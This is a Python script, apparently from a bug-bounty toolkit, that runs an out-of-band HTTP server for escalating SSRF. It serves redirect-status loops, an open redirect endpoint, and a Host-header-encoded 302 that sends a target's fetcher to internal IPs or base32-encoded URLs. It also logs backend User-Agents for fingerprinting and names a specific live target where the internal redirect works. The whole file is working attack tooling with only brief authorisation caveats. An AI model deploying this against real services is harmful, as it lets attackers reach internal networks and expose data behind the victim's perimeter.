#!/usr/bin/env python3
"""oob-responder.py — self-hosted OOB endpoint for SSRF escalation (run on YOUR server).

Two disclosed-corpus techniques need infrastructure you control
(docs/disclosed-reports/HIGH-CRIT-LESSONS-2026-11.md):

  * **redirect loop** — a blind SSRF often becomes readable when the fetcher is
    walked through 301 -> 302 -> 303 -> 307 -> 308 -> ... and finally lands on a
    harmless page: many apps print the chain, the final body or the last status.
    `/loop/<marker>/<n>` answers hop n with the next status in LOOP_STATUSES, then
    redirects to `/final/<marker>`, which returns a small body carrying the marker.
    `/redirect/<marker>?to=<url>` is a single 302 for allowlist checks (only to
    targets YOU are authorised to test).
  * **outbound fingerprint** — every hit is logged as one JSON line (method, path,
    User-Agent, client address, headers). `User-Agent: curl/…` or
    `python-requests/…` says the backend shells out or proxies (a $10k write-up
    started exactly there).

Unlike `interactsh-client`, nothing leaves for a third-party server: the log stays
on the box you run this on. Policy still applies: REDPROG forbids OOB exfiltration
outright, and other programmes must permit OOB.

    python3 scripts/oob-responder.py --port 8088 --log logs/oob.jsonl
    # SSRF target to hand the app:  http://<your-host>:8088/loop/<marker>/0
    # read hits:                    python3 scripts/oob-responder.py --show logs/oob.jsonl
"""
from __future__ import annotations

import argparse
import base64
import binascii
import http.server
import json
import re
import sys
import time
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

LOOP_STATUSES = [301, 302, 303, 307, 308, 301, 302, 303, 307, 308]

# Host-encoded redirect. Some fetchers let us choose only the HOSTNAME: the path is the
# server's own and no port is expressible, so `/redirect/<marker>?to=` is unreachable there
# and the destination has to travel in the name. Measured case (2026-12-17):
# standoff365/webmail1 `biz-confirmation-fetcher-ssrf-blind-20261201` fetches
# `/mailru-domain<server-chosen TOKEN>.html` and `/` over http on a domain `name` we store,
# with field injection on the other parameters REFUTED against a live positive channel. The
# one arm that pays there is a 302 into an internal address, which this answers.
HOST_IPV4 = re.compile(r"^r-(\d{1,3})-(\d{1,3})-(\d{1,3})-(\d{1,3})(?:-p(\d{1,5}))?$")
HOST_B32 = re.compile(r"^rx-([a-z2-7]+)$")


def host_redirect(host: str, token: str):
    """Decode a destination from the Host header, or return None.

    Two leftmost-label forms, both DNS-safe and case-insensitive because resolvers
    lower-case names:

        r-10-112-75-148            -> http://10.112.75.148/
        r-10-112-75-148-p8080      -> http://10.112.75.148:8080/
        rx-<base32 of a full url>  -> that url (a label holds 63 chars, so 37 bytes)

    `token` is a label that must also be present in the name, and WITHOUT it this returns
    None for every host. An open redirector on a public box is a service to whoever finds
    it: the destination is wholly caller-chosen, so anyone who learned the domain could
    aim our host at anything and have the hop come from us. interactsh answers every
    subdomain of its zone, so carrying the token costs nothing — the name we store in the
    target's field is `r-10-112-75-148.<token>.<sink>`.

    Returns (url, None) on a decoded destination, or (None, reason) when a form matched
    but would not decode, so the caller can answer 400 instead of the catch-all 200: a
    typo in a name must not read back as "the fetcher never came".
    """
    if not token:
        return None, None
    labels = host.split(":", 1)[0].strip(".").lower().split(".")
    if token.lower() not in labels[1:]:
        return None, None
    m = HOST_IPV4.match(labels[0])
    if m:
        octets, port = m.group(1, 2, 3, 4), m.group(5)
        if any(int(o) > 255 for o in octets):
            return None, f"octet out of range in {labels[0]}"
        if port is not None and not (1 <= int(port) <= 65535):
            return None, f"port out of range in {labels[0]}"
        hostpart = ".".join(str(int(o)) for o in octets)
        return f"http://{hostpart}{':' + str(int(port)) if port else ''}/", None
    m = HOST_B32.match(labels[0])
    if m:
        raw = m.group(1).upper()
        try:
            url = base64.b32decode(raw + "=" * (-len(raw) % 8)).decode("utf-8")
        except (binascii.Error, ValueError, UnicodeDecodeError) as e:
            return None, f"base32 label does not decode: {e}"
        if not url.startswith(("http://", "https://")):
            return None, "decoded value is not an absolute http(s) URL"
        return url, None
    return None, None


class Handler(http.server.BaseHTTPRequestHandler):
    log_path: Path = Path("oob.jsonl")
    redirect_token: str = ""
    server_version = "cbh-oob/1"

    def _log(self, status: int):
        row = {"at": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "client": self.client_address[0],
               "method": self.command, "path": self.path, "status": status,
               "user_agent": self.headers.get("User-Agent", ""),
               "headers": {k: v for k, v in self.headers.items() if k.lower() not in ("cookie", "authorization")}}
        if getattr(self, "_redirect_to", None):
            row["redirect_to"] = self._redirect_to
        try:
            with self.log_path.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(row, ensure_ascii=False) + "\n")
        except OSError:
            pass

    def _send(self, status: int, body: bytes = b"", headers=None):
        self.send_response(status)
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)
        self._log(status)

    def do_GET(self):  # noqa: N802
        sp = urlsplit(self.path)
        # The host-encoded redirect answers on EVERY path, by design: where it is needed the
        # path belongs to the fetcher and we never see it before the request arrives.
        url, why = host_redirect(self.headers.get("Host", ""), self.redirect_token)
        if url:
            self._redirect_to = url
            return self._send(302, b"", {"Location": url})
        if why:
            return self._send(400, f"cbh-oob host redirect: {why}\n".encode(),
                              {"Content-Type": "text/plain"})
        parts = [p for p in sp.path.split("/") if p]
        if len(parts) >= 3 and parts[0] == "loop":
            marker, n = parts[1], int(parts[2]) if parts[2].isdigit() else 0
            if n < len(LOOP_STATUSES):
                nxt = f"/loop/{marker}/{n + 1}"
                return self._send(LOOP_STATUSES[n], b"", {"Location": nxt})
            return self._send(302, b"", {"Location": f"/final/{marker}"})
        if len(parts) >= 2 and parts[0] == "final":
            return self._send(200, f"cbh-oob-final {parts[1]}\n".encode(), {"Content-Type": "text/plain"})
        if len(parts) >= 2 and parts[0] == "redirect":
            to = (parse_qs(sp.query).get("to") or [""])[0]
            if to.startswith(("http://", "https://")):
                return self._send(302, b"", {"Location": to})
            return self._send(400, b"to= must be an absolute http(s) URL\n")
        return self._send(200, f"cbh-oob {sp.path}\n".encode(), {"Content-Type": "text/plain"})

    do_HEAD = do_GET
    do_POST = do_GET

    def log_message(self, *a):  # quiet stderr; the JSONL log is the record
        pass


def show(path: Path) -> int:
    if not path.exists():
        print(f"no log at {path}")
        return 1
    for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
        try:
            r = json.loads(line)
        except ValueError:
            continue
        ua = r.get("user_agent", "")
        flag = "  <- backend client" if any(k in ua.lower() for k in ("curl", "python", "go-http", "java",
                                                                        "okhttp", "axios", "node-fetch",
                                                                        "wget", "libwww", "guzzle")) else ""
        print(f"{r['at']} {r['client']:15s} {r['method']:5s} {r['status']} {r['path']}  UA={ua[:60]}{flag}")
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--port", type=int, default=8088)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--log", type=Path, default=Path("oob.jsonl"))
    ap.add_argument("--show", type=Path, help="print a hit log and exit")
    ap.add_argument("--redirect-token", default="",
                    help="label a Host must carry to get a host-encoded 302 "
                         "(r-10-112-75-148.<token>.<sink>); unset disables the form")
    a = ap.parse_args(argv)
    if a.show:
        return show(a.show)
    Handler.log_path = a.log
    Handler.redirect_token = a.redirect_token
    a.log.parent.mkdir(parents=True, exist_ok=True)
    srv = http.server.ThreadingHTTPServer((a.bind, a.port), Handler)
    print(f"cbh-oob listening on {a.bind}:{a.port}, log {a.log}"
          + (", host redirect enabled" if a.redirect_token else ""), file=sys.stderr)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
